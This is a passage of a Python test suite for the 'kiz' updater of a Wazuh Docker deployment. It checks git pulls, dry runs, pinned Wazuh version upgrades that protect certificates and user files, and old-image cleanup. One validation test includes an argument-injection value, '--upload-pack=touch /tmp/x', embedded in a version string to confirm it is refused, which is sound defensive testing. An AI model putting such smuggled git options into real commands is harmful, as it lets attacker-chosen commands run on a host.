        self.assertIn("then run again: ./kiz update", r.stderr)
        self.assertNotIn("ACCESS-HINT", r.stdout)

    def test_stops_when_something_the_new_version_needs_is_missing(self):
        r = subprocess.run([str(self.root / "scripts" / "update.sh")], capture_output=True, text=True,
                           cwd=tempfile.gettempdir(), timeout=60, env={**os.environ, "PREFLIGHT": "fail"})
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.calls(), ["preflight update"])

    def test_needs_an_install_first(self):
        (self.root / ".env").unlink()
        r = self.run_update()
        self.assertEqual(r.returncode, 1)
        self.assertIn("./kiz install", r.stderr)
        self.assertEqual(self.calls(), [])

    def test_stops_when_the_wazuh_version_changed(self):
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.15.0\n")
        r = self.run_update()
        self.assertEqual(r.returncode, 1)
        self.assertIn("4.15.0", r.stderr)
        self.assertEqual(self.calls(), ["preflight update"])   # nothing built or started

    def _clone_of_an_upstream(self):
        upstream = Path(self.tmp.name) / "upstream"
        subprocess.run([*self.git, "init", "-q", "-b", "main", str(upstream)], check=True)
        (upstream / "README.md").write_text("v1\n")
        subprocess.run([*self.git, "-C", str(upstream), "add", "."], check=True)
        subprocess.run([*self.git, "-C", str(upstream), "commit", "-qm", "v1"], check=True)
        work = Path(self.tmp.name) / "work"
        subprocess.run(["git", "clone", "-q", str(upstream), str(work)], check=True)
        for item in self.root.iterdir():          # the kiz files in a real checkout
            shutil.move(str(item), str(work / item.name))
        self.root = work
        (upstream / "README.md").write_text("v2\n")
        subprocess.run([*self.git, "-C", str(upstream), "commit", "-qam", "v2"], check=True)
        return upstream

    def test_pulls_new_code_first(self):
        self._clone_of_an_upstream()
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.root / "README.md").read_text(), "v2\n")

    def test_after_the_pull_the_new_update_script_does_the_rest(self):
        # bash keeps running the old file it already opened: steps added by the new version would be skipped
        upstream = Path(self.tmp.name) / "upstream"
        subprocess.run([*self.git, "init", "-q", "-b", "main", str(upstream)], check=True)
        for name in ("scripts", "kiz", "versions.env"):
            src = self.root / name
            (shutil.copytree if src.is_dir() else shutil.copy)(src, upstream / name)
        subprocess.run([*self.git, "-C", str(upstream), "add", "."], check=True)
        subprocess.run([*self.git, "-C", str(upstream), "commit", "-qm", "v1"], check=True)
        work = Path(self.tmp.name) / "work"
        subprocess.run(["git", "clone", "-q", str(upstream), str(work)], check=True)
        shutil.copy(self.root / ".env", work / ".env")
        shutil.copytree(self.root / "vendor", work / "vendor")
        self.root = work
        new = (upstream / "scripts" / "update.sh").read_text().replace('step=""\n', 'step=""\necho new-update.sh >> calls.log\n')
        (upstream / "scripts" / "update.sh").write_text(new)
        subprocess.run([*self.git, "-C", str(upstream), "commit", "-qam", "v2"], check=True)
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("new-update.sh", self.calls())
        self.assertEqual(self.calls().count("core bootstrap"), 1)   # the rest runs once, not twice

    def _dry_run(self, *args):
        # newer releases kiz does not use yet: update-dry-run.sh, here a stand-in that records how it was called
        (self.root / "scripts" / "update-dry-run.sh").write_text(
            '#!/usr/bin/env bash\necho "check-updates $*" >> "$(dirname "$0")/../calls.log"\necho "ZABBIX_VERSION: 8.0.0 -> 8.0.2"\n')
        (self.root / "scripts" / "update-dry-run.sh").chmod(0o755)
        return subprocess.run([str(self.root / "scripts" / "update.sh"), "--dry-run", *args], capture_output=True,
                              text=True, cwd=tempfile.gettempdir(), timeout=60)

    def _dry_run_env(self, **env):
        self._dry_run()
        (self.root / "calls.log").unlink()
        return subprocess.run([str(self.root / "scripts" / "update.sh"), "--dry-run"], capture_output=True,
                              text=True, cwd=tempfile.gettempdir(), timeout=60, env={**os.environ, **env})

    def test_dry_run_shows_what_update_would_change_and_changes_nothing(self):
        upstream = self._clone_of_an_upstream()
        (upstream / "versions.env").write_text("WAZUH_VERSION=4.14.9\nZABBIX_VERSION=8.0.1\n")
        subprocess.run([*self.git, "-C", str(upstream), "add", "."], check=True)
        subprocess.run([*self.git, "-C", str(upstream), "commit", "-qm", "Zabbix 8.0.1"], check=True)
        r = self._dry_run()
        self.assertEqual(r.returncode, 0, r.stderr)
        out = r.stdout + r.stderr
        self.assertIn("v2", out)                                   # the new kiz changes, by their titles
        self.assertIn("Zabbix 8.0.1", out)
        self.assertIn("ZABBIX_VERSION=8.0.1", out)                 # the versions they bring
        self.assertIn("ZABBIX_VERSION: 8.0.0 -> 8.0.2", out)       # newer releases kiz does not use yet
        self.assertEqual((self.root / "README.md").read_text(), "v1\n")   # nothing pulled
        # nothing built, started or applied, nor removed
        self.assertEqual(self.calls(), ["check-updates ", "agent-key prune wazuh --dry-run"])

    def test_dry_run_can_send_the_report(self):
        r = self._dry_run("--notify")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.calls(), ["check-updates --notify", "agent-key prune wazuh --dry-run"])

    def test_dry_run_outside_a_git_checkout_still_checks_releases(self):
        r = self._dry_run()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("not a git checkout", r.stdout + r.stderr)
        self.assertEqual(self.calls(), ["check-updates ", "agent-key prune wazuh --dry-run"])

    def test_dry_run_names_the_wazuh_registrations_update_would_remove(self):
        r = self._dry_run_env(PRUNE_DRY="  app02 (ID 003)\n  kiz-server (ID 001)\n")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("close Wazuh's enrollment (port 1515) and remove these registrations kiz did not key", r.stdout)
        self.assertIn("  app02 (ID 003)\n  kiz-server (ID 001)\n", r.stdout)
        quiet = self._dry_run_env(PRUNE_DRY="")
        self.assertNotIn("registrations kiz did not key", quiet.stdout + quiet.stderr)

    def test_dry_run_still_shows_the_list_when_part_of_it_could_not_be_checked(self):
        r = self._dry_run_env(PRUNE_DRY="  app02 (ID 003)\n", PRUNE_DRY_FAIL="1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("  app02 (ID 003)\n", r.stdout)
        self.assertIn("could not check all of the Wazuh registrations", r.stderr)

    def test_keeps_local_changes_and_skips_the_pull(self):
        self._clone_of_an_upstream()
        (self.root / "README.md").write_text("my change\n")
        r = self.run_update()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.root / "README.md").read_text(), "my change\n")
        self.assertIn("local changes", r.stderr)
        self.assertIn("core bootstrap", self.calls())


DOCKER_STUB = """#!/usr/bin/env bash
case "$DOCKER_STATE:$1" in
  denied:info) echo "permission denied while trying to connect to the Docker daemon socket" >&2; exit 1 ;;
  down:info) echo "Cannot connect to the Docker daemon. Is the docker daemon running?" >&2; exit 1 ;;
  *:info) [[ "$*" != *DockerRootDir* ]] || echo "${DOCKER_ROOT-/var/lib/docker}"; exit 0 ;;
  *:compose) [[ "$COMPOSE_VERSION" == none ]] && exit 1; echo "${COMPOSE_VERSION:-2.27.0}" ;;
  *:buildx) [[ "$BUILDX_VERSION" == none ]] && exit 1; echo "github.com/docker/buildx v${BUILDX_VERSION:-0.38.1} abc" ;;
  *:ps) if [[ "$*" == *-aq* ]]; then printf '%s\\n' "${KIZ_CONTAINERS:-}"; else printf '%s\\n' "${KIZ_PORTS:-}"; fi ;;   # kiz's own containers (a re-run)
esac
"""

OS_RELEASE = {
    "ubuntu": 'ID=ubuntu\nVERSION_ID="24.04"\nPRETTY_NAME="Ubuntu 24.04.1 LTS"\n',
    "debian": 'ID=debian\nVERSION_ID="13"\nPRETTY_NAME="Debian GNU/Linux 13 (trixie)"\n',
    "rocky": 'ID="rocky"\nID_LIKE="rhel centos fedora"\nVERSION_ID="9.5"\nPRETTY_NAME="Rocky Linux 9.5"\n',
}



class WazuhUpgradeTest(UpdateScriptTest):
    """./kiz update after versions.env moved WAZUH_VERSION (a new kiz, or the developer's change): it checks Wazuh's
    official files of that version out in place, in the checkout ./kiz install made. Files git does not track stay
    as they are: the certificates (some owned by Wazuh's uid 999, mode 400: kiz server's user cannot read them, so
    they are never copied or moved) and what the user put there. The official repository is a local one with the
    tags; kiz's URL reaches it through git's insteadOf, as a user's git reaches github.com."""

    VERSIONS = ("4.9.0", "4.14.9", "4.14.10", "4.14.11")

    def setUp(self):
        super().setUp()
        self.upstream = Path(self.tmp.name) / "wazuh-docker-upstream"
        subprocess.run(["git", "init", "-q", str(self.upstream)], check=True)
        for v in self.VERSIONS:
            self.release(v)
        self.git_env = {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": f"url.file://{self.upstream}.insteadOf",
                        "GIT_CONFIG_VALUE_0": "https://github.com/wazuh/wazuh-docker"}
        # kiz server as ./kiz install left it at 4.14.9: the official shallow clone, kiz's version file, the
        # certificates Wazuh's generator made (the folder 500, the files 400)
        self.vendor = self.root / "vendor" / "wazuh-docker"
        shutil.rmtree(self.vendor)
        subprocess.run(["git", "-c", "advice.detachedHead=false", "clone", "-q", "--depth", "1", "--branch", "v4.14.9",
                        f"file://{self.upstream}", str(self.vendor)], check=True)
        (self.vendor / ".kiz-version").write_text("4.14.9\n")
        self.certs = self.vendor / "single-node" / "config" / "wazuh_indexer_ssl_certs"
        self.certs.mkdir()
        for name in ("root-ca.pem", "root-ca.key", "admin.pem", "wazuh.manager-key.pem", "root-ca-manager.pem"):
            (self.certs / name).write_text(f"kiz server's own {name}\n")
            (self.certs / name).chmod(0o400)
        self.certs.chmod(0o500)
        self.addCleanup(self.writable, self.root / "vendor")
        # the certificates step of ./kiz install (keeps a complete set): tested in InstallScriptTest
        (self.root / "scripts" / "install-certs.sh").write_text(
            '#!/usr/bin/env bash\necho "install-certs" >> "$(dirname "$0")/../calls.log"\n')
        (self.root / "scripts" / "install-certs.sh").chmod(0o755)
        # ./kiz also records, at each call, which Wazuh files are checked out and which version kiz says started
        kiz = (self.root / "kiz").read_text().replace(
            'echo "$*" >> "$(dirname "$0")/calls.log"\n',
            'echo "$*" >> "$(dirname "$0")/calls.log"\n'
            'v="$(dirname "$0")/vendor/wazuh-docker"\n'
            'echo "$1 files=$(sed -n "s/.*wazuh-manager://p" "$v/single-node/docker-compose.yml" 2>/dev/null)'
            ' started=$(cat "$v/.kiz-version" 2>/dev/null)" >> "$(dirname "$0")/states.log"\n', 1)
        (self.root / "kiz").write_text(kiz)
        self.pin("4.14.9")   # versions.env of the kiz that installed it

    def release(self, v, volumes=("wazuh_etc", "wazuh-indexer-data"), services=("wazuh.manager", "wazuh.indexer",
                                                                               "wazuh.dashboard")):
        up = self.upstream / "single-node"
        (up / "config" / "wazuh_indexer").mkdir(parents=True, exist_ok=True)
        (up / ".gitignore").write_text("config/wazuh_indexer_ssl_certs/\n")   # as wazuh-docker's own
        images = dict(zip(services, ("wazuh-manager", "wazuh-indexer", "wazuh-dashboard")))
        (up / "docker-compose.yml").write_text(
            "services:\n" + "".join(f"  {svc}:\n    image: wazuh/{img}:{v}\n" for svc, img in images.items())
            + "\nvolumes:\n" + "".join(f"  {vol}:\n" for vol in volumes))
        (up / "config" / "wazuh_indexer" / "internal_users.yml").write_text(f"# users of {v}\n")
        (up / "README.md").write_text(f"wazuh-docker {v}\n")
        subprocess.run(["git", "-C", str(self.upstream), "add", "-A"], check=True)
        subprocess.run([*self.git, "-C", str(self.upstream), "commit", "-q", "-m", v], check=True)
        subprocess.run(["git", "-C", str(self.upstream), "tag", "-f", f"v{v}"], check=True, capture_output=True)

    @staticmethod
    def writable(folder):
        for d, _, _ in os.walk(folder):
            os.chmod(d, 0o700)

    def pin(self, version, commit=None):
        """versions.env as a kiz of that Wazuh: the version, and wazuh-docker's commit its tag pointed to."""
        tag = subprocess.run(["git", "-C", str(self.upstream), "rev-parse", "--verify", "--quiet",
                              f"refs/tags/v{version}^{{commit}}"],
                             capture_output=True, text=True).stdout.strip()
        text = re.sub(r"(?m)^(WAZUH_VERSION|WAZUH_DOCKER_COMMIT)=.*\n", "", (self.root / "versions.env").read_text())
        (self.root / "versions.env").write_text(
            f"WAZUH_VERSION={version}\nWAZUH_DOCKER_COMMIT={commit or tag or '0' * 40}\n" + text)

    def upgrade(self, **env):
        return self.update_with(**self.git_env, **env)

    def official(self):
        return (self.vendor / "single-node" / "docker-compose.yml").read_text()

    def certificates(self):
        """Each file's content, mode and inode: an untouched file keeps all three."""
        return {f.name: (f.read_text() if os.access(f, os.R_OK) else None, f.stat().st_mode, f.stat().st_ino)
                for f in sorted(self.certs.iterdir())} | {".": (None, self.certs.stat().st_mode, self.certs.stat().st_ino)}

    def git_out(self, *args):
        return subprocess.run(["git", "-C", str(self.vendor), *args], capture_output=True, text=True).stdout.strip()

    def states(self):
        f = self.root / "states.log"
        return f.read_text().splitlines() if f.exists() else []

    def leftovers(self):
        return sorted(p.name for p in (self.root / "vendor").iterdir() if p.name != "wazuh-docker")

    def test_a_new_wazuh_version_checks_its_official_files_out_and_leaves_the_certificates_untouched(self):
        before = self.certificates()
        (self.vendor / "notes.txt").write_text("the user's own file\n")
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.10", self.official())
        self.assertEqual(self.git_out("describe", "--tags", "--exact-match"), "v4.14.10")
        self.assertEqual(self.git_out("status", "--porcelain", "--untracked-files=no"), "")   # Wazuh's own, as is
        self.assertEqual(self.certificates(), before)                         # not read, copied or moved
        self.assertEqual((self.vendor / "notes.txt").read_text(), "the user's own file\n")
        self.assertEqual((self.vendor / ".kiz-version").read_text().strip(), "4.14.10")
        self.assertIn("install-certs", self.calls())                         # a set the new version needs more of
        # the passwords and the start read the new files; kiz says 4.14.10 started only when it starts it
        self.assertIn("wazuh-passwords env", self.calls())
        self.assertLess(self.calls().index("install-certs"), self.calls().index("up -d --remove-orphans"))
        [up] = [line for line in self.states() if line.startswith("up ")]
        self.assertEqual(up, "up files=4.14.10 started=4.14.10")
        [build] = [line for line in self.states() if line.startswith("build ")]
        self.assertEqual(build, "build files=4.14.10 started=4.14.9")
        self.assertIn("Wazuh 4.14.9 -> 4.14.10", r.stdout + r.stderr)
        self.assertEqual(self.leftovers(), [])
        shutil.rmtree(self.upstream)                                          # again: nothing to fetch
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("Wazuh 4.14.9 -> 4.14.10", r.stdout + r.stderr)

    def test_wazuh_files_changed_on_this_machine_stop_the_upgrade_and_are_named_with_one_command_that_puts_them_back(self):
        (self.vendor / "single-node" / "config" / "wazuh_indexer" / "internal_users.yml").write_text("# changed\n")
        (self.vendor / "single-node" / "README.md").unlink()
        (self.vendor / "single-node" / "a b.yml").write_text("added\n")   # added to git's index: no file at HEAD
        subprocess.run(["git", "-C", str(self.vendor), "add", "single-node/a b.yml",
                        "single-node/config/wazuh_indexer/internal_users.yml"], check=True)   # staged too
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertNotEqual(r.returncode, 0)
        for rel in ("single-node/config/wazuh_indexer/internal_users.yml", "single-node/README.md", "single-node/a\\ b.yml"):
            self.assertIn(f"  {rel}\n", r.stderr)
        self.assertIn("git -C vendor/wazuh-docker reset --hard HEAD", r.stderr)   # staged or not, every kind
        self.assertIn("certificates", r.stderr)                                    # what it does not touch
        self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())
        self.assertEqual((self.vendor / ".kiz-version").read_text().strip(), "4.14.9")
        self.assertEqual(self.git_out("tag", "--list", "v4.14.10"), "")      # nothing fetched
        self.assertNotIn("up -d --remove-orphans", self.calls())
        # the command it gives works: the next update goes on, the certificates as they were
        before = self.certificates()
        subprocess.run(["git", "-C", "vendor/wazuh-docker", "reset", "--hard", "HEAD"], cwd=self.root, check=True,
                       capture_output=True)
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.certificates(), before)

    def test_a_version_older_than_the_one_that_ran_is_refused(self):
        # Wazuh's indexer does not read data a newer version wrote; 4.9.0 is older though "4.9" > "4.14" as text
        for older in ("4.14.8", "4.9.0"):
            with self.subTest(older=older):
                self.pin(older)
                r = self.upgrade()
                self.assertNotEqual(r.returncode, 0)
                self.assertIn(f"Wazuh {older}, which is older than 4.14.9", r.stderr)
                self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())
                self.assertNotIn("up -d --remove-orphans", self.calls())

    def test_going_back_is_allowed_while_the_new_version_has_not_started(self):
        # the update stopped before it started 4.14.10 (a build that failed): versions.env put back to 4.14.9
        self.pin("4.14.10")
        r = self.upgrade(KIZ_FAIL="build")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("wazuh/wazuh-manager:4.14.10", self.official())
        self.assertEqual((self.vendor / ".kiz-version").read_text().strip(), "4.14.9")
        self.pin("4.14.9")
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())

    def test_a_version_that_cannot_be_fetched_leaves_the_running_one_as_it_was(self):
        before = self.certificates()
        for case, env in (("no such tag", {}), ("no network", {"GIT_CONFIG_VALUE_0": "https://invalid.invalid/x"})):
            with self.subTest(case=case):
                self.pin("4.14.12")
                r = self.update_with(**{**self.git_env, **env}) if case == "no such tag" else \
                    self.update_with(GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="url.file:///nonexistent/x.insteadOf",
                                     GIT_CONFIG_VALUE_0="https://github.com/wazuh/wazuh-docker")
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("wazuh-docker v4.14.12", r.stderr)
                self.assertIn("./kiz update", r.stderr)                      # what to run once it can be fetched
                self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())
                self.assertEqual(self.certificates(), before)
                self.assertEqual(self.leftovers(), [])
                self.assertNotIn("up -d --remove-orphans", self.calls())

    def test_an_update_that_stopped_after_the_checkout_finishes_on_the_next_run(self):
        self.pin("4.14.10")
        for fail in ("core", "up"):   # the bootstrap after the start; the start itself
            with self.subTest(fail=fail):
                r = self.upgrade(KIZ_FAIL=fail)
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("./kiz update", r.stderr)
                r = self.upgrade()
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn("wazuh/wazuh-manager:4.14.10", self.official())
                self.assertEqual(self.git_out("status", "--porcelain", "--untracked-files=no"), "")

    def test_a_checkout_cut_off_halfway_is_finished_by_the_next_run(self):
        # the machine stopped while git wrote the new files: some are new, HEAD is still the old tag
        self.pin("4.14.10")
        (self.vendor / ".kiz-upgrading").write_text("4.14.10\n")   # kiz's mark: the checkout was started by kiz
        (self.vendor / "single-node" / "README.md").write_text("wazuh-docker 4.14.10\n")
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.git_out("describe", "--tags", "--exact-match"), "v4.14.10")
        self.assertEqual(self.git_out("status", "--porcelain", "--untracked-files=no"), "")
        self.assertFalse((self.vendor / ".kiz-upgrading").exists())

    def test_a_users_file_where_the_new_version_puts_one_of_its_own_is_never_overwritten(self):
        # git refuses that checkout; kiz must not then force it on the next run
        (self.upstream / "single-node" / "new.conf").write_text("wazuh's\n")
        subprocess.run(["git", "-C", str(self.upstream), "add", "-A"], check=True)
        subprocess.run([*self.git, "-C", str(self.upstream), "commit", "-q", "-m", "new.conf"], check=True)
        subprocess.run(["git", "-C", str(self.upstream), "tag", "-f", "v4.14.11"], check=True, capture_output=True)
        (self.vendor / "single-node" / "new.conf").write_text("the user's\n")
        self.pin("4.14.11")
        for _ in range(2):
            r = self.upgrade()
            self.assertNotEqual(r.returncode, 0)
            self.assertIn("single-node/new.conf", r.stderr)
            self.assertEqual((self.vendor / "single-node" / "new.conf").read_text(), "the user's\n")
            self.assertFalse((self.vendor / ".kiz-upgrading").exists())

    def test_a_forced_checkout_after_a_cut_never_overwrites_a_users_file(self):
        # cut off after kiz wrote its mark (Ctrl+C): the next run forces the checkout, but not over the user's file
        (self.upstream / "single-node" / "new.conf").write_text("wazuh's\n")
        subprocess.run(["git", "-C", str(self.upstream), "add", "-A"], check=True)
        subprocess.run([*self.git, "-C", str(self.upstream), "commit", "-q", "-m", "new.conf"], check=True)
        subprocess.run(["git", "-C", str(self.upstream), "tag", "-f", "v4.14.11"], check=True, capture_output=True)
        (self.vendor / "single-node" / "new.conf").write_text("the user's\n")
        (self.vendor / ".kiz-upgrading").write_text("4.14.11\n")
        self.pin("4.14.11")
        r = self.upgrade()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("single-node/new.conf", r.stderr)
        self.assertEqual((self.vendor / "single-node" / "new.conf").read_text(), "the user's\n")

    def test_a_mark_of_another_version_forces_nothing(self):
        # a checkout to 4.14.11 cut off, then a kiz of 4.14.10: the user's change since is said, not overwritten
        (self.vendor / ".kiz-upgrading").write_text("4.14.11\n")
        (self.vendor / "single-node" / "README.md").write_text("the user's change\n")
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("single-node/README.md", r.stderr)
        self.assertEqual((self.vendor / "single-node" / "README.md").read_text(), "the user's change\n")

    def test_a_tag_that_moved_to_another_commit_is_refused(self):
        # wazuh-docker's compose file runs as it is (mounts, privileges): only the commit kiz pinned is taken
        self.pin("4.14.10")
        self.release("4.14.10")   # the same tag, now another commit
        r = self.upgrade()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("WAZUH_DOCKER_COMMIT", r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())
        self.assertNotIn("up -d --remove-orphans", self.calls())

    def test_a_version_that_is_not_a_version_is_refused(self):
        for bad in ("latest", "4.14.10 --upload-pack=touch /tmp/x", "-4.14.10", ""):
            with self.subTest(bad=bad):
                text = (self.root / "versions.env").read_text()
                (self.root / "versions.env").write_text(re.sub(r"(?m)^WAZUH_VERSION=.*$", f"WAZUH_VERSION={bad}", text)
                                                        if "WAZUH_VERSION=" in text else f"WAZUH_VERSION={bad}\n" + text)
                r = self.upgrade()
                self.assertNotEqual(r.returncode, 0)
                self.assertIn("WAZUH_VERSION", r.stderr)
                self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())

    def test_the_certificates_step_runs_also_when_the_run_that_checked_out_stopped_before_it(self):
        self.pin("4.14.10")
        self.upgrade(KIZ_FAIL="build")
        (self.root / "calls.log").unlink()
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("install-certs", self.calls())

    def test_a_compose_file_kiz_cannot_read_the_names_of_stops_the_upgrade(self):
        # nothing read from the running version's file would let every service and volume go unnoticed
        self.writable(self.root / "vendor")
        shutil.rmtree(self.vendor)
        (self.upstream / "single-node" / "docker-compose.yml").write_text(
            "{services: {wazuh.manager: {image: 'wazuh/wazuh-manager:4.14.9'}}}\n")
        subprocess.run(["git", "-C", str(self.upstream), "commit", "-qam", "flow"], check=True,
                       env={**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com",
                            "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@example.com"})
        subprocess.run(["git", "-C", str(self.upstream), "tag", "-f", "v4.14.9"], check=True, capture_output=True)
        subprocess.run(["git", "-c", "advice.detachedHead=false", "clone", "-q", "--depth", "1", "--branch", "v4.14.9",
                        f"file://{self.upstream}", str(self.vendor)], check=True)
        (self.vendor / ".kiz-version").write_text("4.14.9\n")
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("could not read", r.stderr)
        self.assertNotIn("up -d --remove-orphans", self.calls())

    def test_a_version_whose_volumes_or_services_are_gone_is_refused_before_anything_changes(self):
        # --remove-orphans would drop the old containers and start on new, empty volumes: alerts and agent keys gone
        for case, kw in (("a volume renamed", {"volumes": ("wazuh_etc", "wazuh-indexer-data-v2")}),
                         ("a service renamed", {"services": ("wazuh.manager", "wazuh1.indexer", "wazuh.dashboard")})):
            with self.subTest(case=case):
                self.release("4.14.11", **kw)
                self.pin("4.14.11")
                r = self.upgrade()
                self.assertNotEqual(r.returncode, 0)
                self.assertRegex(r.stderr, "wazuh-indexer-data|wazuh.indexer")
                self.assertIn("wazuh/wazuh-manager:4.14.9", self.official())
                self.assertNotIn("up -d --remove-orphans", self.calls())

    def test_a_checkout_without_kizs_version_file_is_upgraded_from_its_tag(self):
        # an install from before .kiz-version, or one whose write failed: its clean tag says the version
        (self.vendor / ".kiz-version").unlink()
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.10", self.official())

    def test_a_developers_full_clone_on_a_branch_is_upgraded_too(self):
        self.writable(self.root / "vendor")
        shutil.rmtree(self.vendor)
        subprocess.run(["git", "clone", "-q", f"file://{self.upstream}", str(self.vendor)], check=True)
        subprocess.run(["git", "-C", str(self.vendor), "-c", "advice.detachedHead=false", "checkout", "-q", "v4.14.9"],
                       check=True)
        (self.vendor / ".kiz-version").write_text("4.14.9\n")
        self.pin("4.14.10")
        r = self.upgrade()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.10", self.official())



class OldImagesTest(unittest.TestCase):
    """scripts/update-old-images.sh, after ./kiz update started the new Wazuh: the images of Wazuh's three parts that
    versions.env no longer pins go (each is 2-3 GB: an upgrade filled the dev EC2's 38 GB disk on 2026-11-22). Docker
    is a stand-in that lists images and containers as a real one does."""

    PIN = {"wazuh/wazuh-manager": "a" * 64, "wazuh/wazuh-indexer": "b" * 64, "wazuh/wazuh-dashboard": "c" * 64}

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "update-old-images.sh", self.root / "scripts")
        copy_ui_lib(self.root)
        keys = {"wazuh/wazuh-manager": "WAZUH_MANAGER_IMAGE", "wazuh/wazuh-indexer": "WAZUH_INDEXER_IMAGE",
                "wazuh/wazuh-dashboard": "WAZUH_DASHBOARD_IMAGE"}
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.10\n" + "".join(
            f"{keys[r]}={r}:4.14.10@sha256:{d}\n" for r, d in self.PIN.items()))
        # images: "<repo> <tag> <id> <digest>" lines; containers: the image IDs they were made from
        (self.root / "bin").mkdir()
        (self.root / "bin" / "docker").write_text("""#!/usr/bin/env bash
d="$(dirname "$0")/.."
echo "$*" >> "$d/docker.log"
case "$1 $2" in
  "images --no-trunc") repo="${@: -1}"; awk -v r="$repo" '$1 == r { print $3 " " $4 " " $2 }' "$d/images" ;;
  "ps -aq") cat "$d/containers" ;;
  "inspect -f") shift 3; for c in "$@"; do sed -n "s/^$c //p" "$d/container-images"; done ;;
  "image rm") [[ "${RM_FAIL:-}" == "$3" ]] && { echo "conflict: unable to remove $3" >&2; exit 1; }; echo "Deleted: $3" ;;
esac
""")
        (self.root / "bin" / "docker").chmod(0o755)
        self.images([])
        self.containers({})

    def images(self, rows):
        (self.root / "images").write_text("".join(" ".join(r) + "\n" for r in rows))

    def containers(self, made_from):
        (self.root / "containers").write_text("".join(f"{c}\n" for c in made_from))
        (self.root / "container-images").write_text("".join(f"{c} {i}\n" for c, i in made_from.items()))

    def run_it(self, **env):
        return subprocess.run([str(self.root / "scripts" / "update-old-images.sh")], capture_output=True, text=True,
                              cwd=self.root, timeout=30,
                              env={**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", **env})

    def removed(self):
        log = (self.root / "docker.log").read_text() if (self.root / "docker.log").exists() else ""
        return [line.split()[2] for line in log.splitlines() if line.startswith("image rm")]

    def test_the_previous_wazuhs_images_go_and_the_pinned_ones_stay(self):
        self.images([("wazuh/wazuh-manager", "4.14.9", "sha256:old1", "sha256:" + "9" * 64),     # pulled by tag
                     ("wazuh/wazuh-indexer", "<none>", "sha256:old2", "sha256:" + "8" * 64),     # pulled by digest
                     ("wazuh/wazuh-manager", "<none>", "sha256:new1", "sha256:" + "a" * 64),
                     ("wazuh/wazuh-indexer", "<none>", "sha256:new2", "sha256:" + "b" * 64),
                     ("wazuh/wazuh-dashboard", "<none>", "sha256:new3", "sha256:" + "c" * 64)])
        self.containers({"c1": "sha256:new1", "c2": "sha256:new2", "c3": "sha256:new3"})
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(sorted(self.removed()), ["sha256:old1", "sha256:old2"])
        self.assertIn("wazuh/wazuh-manager:4.14.9", r.stdout)                   # says what went
        self.assertIn("wazuh/wazuh-indexer@sha256:888888888888", r.stdout)

    def test_an_image_a_container_still_uses_stays(self):
        # a container not recreated (the start failed halfway), or one the user made from it
        self.images([("wazuh/wazuh-manager", "4.14.9", "sha256:old1", "sha256:" + "9" * 64)])
        self.containers({"c1": "sha256:old1"})
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.removed(), [])

    def test_only_wazuhs_three_parts_are_looked_at(self):
        # the certificates' generator and every other image are not this script's
        self.images([("wazuh/wazuh-certs-generator", "0.0.3", "sha256:gen", "sha256:" + "7" * 64),
                     ("freshrss/freshrss", "latest", "sha256:app", "sha256:" + "6" * 64)])
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.removed(), [])

    def test_an_image_docker_does_not_remove_is_said_and_the_update_goes_on(self):
        self.images([("wazuh/wazuh-manager", "4.14.9", "sha256:old1", "sha256:" + "9" * 64)])
        r = self.run_it(RM_FAIL="sha256:old1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("wazuh/wazuh-manager:4.14.9", r.stderr)
        self.assertIn("docker image rm sha256:old1", r.stderr)                 # how to remove it by hand

    def test_images_docker_cannot_list_are_said(self):
